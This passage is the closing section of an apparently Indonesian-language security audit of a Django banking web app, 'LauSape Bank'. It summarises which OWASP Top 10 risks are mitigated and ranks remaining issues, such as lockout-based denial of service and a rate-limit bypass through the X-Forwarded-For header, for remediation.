Perilaku ini sesuai desain Django agar form JavaScript dapat membaca token. Risiko hanya muncul jika ada XSS yang berhasil — yang saat ini sudah dimitigasi. Tidak perlu perubahan, namun perlu didokumentasikan dalam threat model.

### 6.3 Kesimpulan

Aplikasi **LauSape Bank** menunjukkan postur keamanan yang baik pada area klasik OWASP Top 10. **SQL Injection**, **CSRF**, dan **XSS** termitigasi sepenuhnya berkat penggunaan Django ORM, `CsrfViewMiddleware`, dan template auto-escape. Mekanisme **broken authentication** sebagian besar tertangani melalui password hashing PBKDF2-SHA256, account lockout, session fixation prevention, dan IP-based rate limiting.

Dua kerentanan dengan tingkat risiko Sedang–Tinggi yang harus diprioritaskan untuk perbaikan adalah **Account Lockout DoS** dan **Rate Limit Bypass via X-Forwarded-For**. Selain itu, terdapat sejumlah temuan konfigurasi keamanan (CSP yang longgar, SRI missing, server banner) berisiko rendah hingga sedang yang sebaiknya diperbaiki sebelum aplikasi diangkat ke environment production.

---
